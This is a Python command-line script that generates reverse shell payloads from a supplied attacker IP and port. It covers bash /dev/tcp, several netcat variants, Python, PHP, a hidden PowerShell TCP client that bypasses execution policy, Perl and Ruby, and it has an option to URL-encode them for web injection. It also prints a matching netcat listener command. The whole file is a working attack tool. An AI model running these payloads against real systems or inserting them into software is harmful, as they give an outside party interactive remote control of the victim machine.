#!/usr/bin/env python3
import argparse
import urllib.parse

def bash_reverse(ip, port):
    return f"bash -i >& /dev/tcp/{ip}/{port} 0>&1"

def netcat_reverse(ip, port):
    shells = []
    shells.append(f"nc -e /bin/bash {ip} {port}")
    shells.append(f"nc -e /bin/sh {ip} {port}")
    shells.append(f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f")
    return shells

def python_reverse(ip, port):
    shells = []
    shells.append(f"python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(\"/bin/bash\")'")
    shells.append(f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn(\"/bin/bash\")'")
    return shells

def php_reverse(ip, port):
    return f"php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"

def powershell_reverse(ip, port):
    return f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient(\"{ip}\",{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"

def perl_reverse(ip, port):
    return f"perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'"

def ruby_reverse(ip, port):
    return f"ruby -rsocket -e'f=TCPSocket.open(\"{ip}\",{port}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'"

def main():
    parser = argparse.ArgumentParser(description="Reverse Shell Generator")
    parser.add_argument("ip", help="Attacker IP (LHOST)")
    parser.add_argument("port", help="Attacker port (LPORT)")
    parser.add_argument("--type", choices=['bash', 'nc', 'python', 'php', 'powershell', 'perl', 'ruby', 'all'], 
                        default='all', help="Shell type to generate")
    parser.add_argument("--urlencode", action="store_true", help="URL encode the output")
    
    args = parser.parse_args()
    
    print(f"[*] Reverse Shell Generator")
    print(f"[*] LHOST: {args.ip}")
    print(f"[*] LPORT: {args.port}")
    print(f"\n[*] Listener command:")
    print(f"nc -lvnp {args.port}\n")
    
    def output_shell(name, payload):
        if isinstance(payload, list):
            for idx, p in enumerate(payload, 1):
                final = urllib.parse.quote(p) if args.urlencode else p
                print(f"--- {name} #{idx} ---")
                print(final)
                print()
        else:
            final = urllib.parse.quote(payload) if args.urlencode else payload
            print(f"--- {name} ---")
            print(final)
            print()
    
    if args.type == 'all' or args.type == 'bash':
        output_shell("Bash", bash_reverse(args.ip, args.port))
    
    if args.type == 'all' or args.type == 'nc':
        output_shell("Netcat", netcat_reverse(args.ip, args.port))
    
    if args.type == 'all' or args.type == 'python':
        output_shell("Python", python_reverse(args.ip, args.port))
    
    if args.type == 'all' or args.type == 'php':
        output_shell("PHP", php_reverse(args.ip, args.port))
    
    if args.type == 'all' or args.type == 'powershell':
        output_shell("PowerShell", powershell_reverse(args.ip, args.port))
    
    if args.type == 'all' or args.type == 'perl':
        output_shell("Perl", perl_reverse(args.ip, args.port))
    
    if args.type == 'all' or args.type == 'ruby':
        output_shell("Ruby", ruby_reverse(args.ip, args.port))

if __name__ == "__main__":
    main()
